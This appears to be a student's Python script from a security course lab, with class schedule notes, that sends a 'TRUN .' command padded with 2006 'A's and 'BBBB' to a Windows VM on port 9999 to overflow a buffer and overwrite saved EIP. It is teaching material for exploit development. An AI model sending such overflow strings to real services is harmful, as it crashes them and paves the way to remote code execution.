# On Kali VM
'''
For next week (week 14):
    1. Watch video posted for Week14_Dynamic_Linking (No in-person class)
    2. Both Assn are due on Nov 30, Monday (Quiz 6 and Assn 7)
    3. Meet in-person on Dec 1, Tuesday for Module 8

In Class Activity 1, fuzzer.py (slide 14)
Goal is to determine exact no. of A's needed to overwrite saved EIP with "BBBB".
'''

import socket # ... create TCP / UDP connection, bind to ports, send / receive data ...

tip = "192.168.1.XX" # Target IP address (Windows VM IP)
port = 9999 # Target Windows Port
myEIP = "BBBB" # BBBB will help identify we have hit the EIP register
length = 2006 # Adjust length to find crash point, based on buf size 2000, crash occurs after 2000 bytes

# Construct Bad String: cmd + Garbage + EIP + \r\n (TRUN . is the required prefix)
badstring = "TRUN ." + ("A" * length) + myEIP + "\r\n"

try:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((tip, port)) # Establish a TCP connection
    print(f"Sending badstring with length: {length}")
    s.send(badstring.encode()) # Transmit badstring constructed to trigger overflow
    s.close() # close socket connection
    print("Payload Sent")

except Exception as e:
    print(f"Could not connect to server: {e}")

'''
(tentative output)
EBP: 41414141 (overwritten by "A"s)
EIP: 42424242 (overwritten by "BBBB")
Status: Access violation when executing ...
'''